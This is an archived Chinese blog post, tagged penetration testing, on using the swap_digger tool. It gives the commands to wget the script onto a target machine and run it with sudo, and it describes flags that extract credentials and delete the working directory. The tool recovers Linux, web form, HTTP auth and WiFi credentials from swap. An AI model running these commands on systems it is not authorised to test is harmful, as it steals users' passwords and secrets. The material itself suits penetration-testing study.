---
title: swap_digger使用方法
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/01/13/swap-digger%E4%BD%BF%E7%94%A8%E6%96%B9%E6%B3%95
published_at: '2024-01-13'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- 渗透测试
summary: swap_digger使用方法在目标机器上下载并运行： 123wget https://raw.githubusercontent.com/sevagas/swap_digger/master/swap_digger.shchmod
  +x swap_digger.shsudo ./swap_digger.sh -vx...
license: 版权归原作者所有
content_hash: sha256:15e38c3d458f54490c0a2b1ecdc2e0e2949b9c50e7ee87ed6295b5a65eef2ca2
---

> **原文标题**：swap_digger使用方法
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/01/13/swap-digger%E4%BD%BF%E7%94%A8%E6%96%B9%E6%B3%95>
> **发布日期**：2024-01-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

在目标机器上下载并运行：

```bash
wget https://raw.githubusercontent.com/sevagas/swap_digger/master/swap_digger.sh
chmod +x swap_digger.sh
sudo ./swap_digger.sh -vx -c
```

-v输出冗余信息 -x获取扩展凭证 -c自动删除生成的工作目录。

功能有：自动提取swap并搜索Linux用户凭证、Web表单凭证、Web表单电子邮件、HTTP基本认证、WiFi SSID和密钥等。
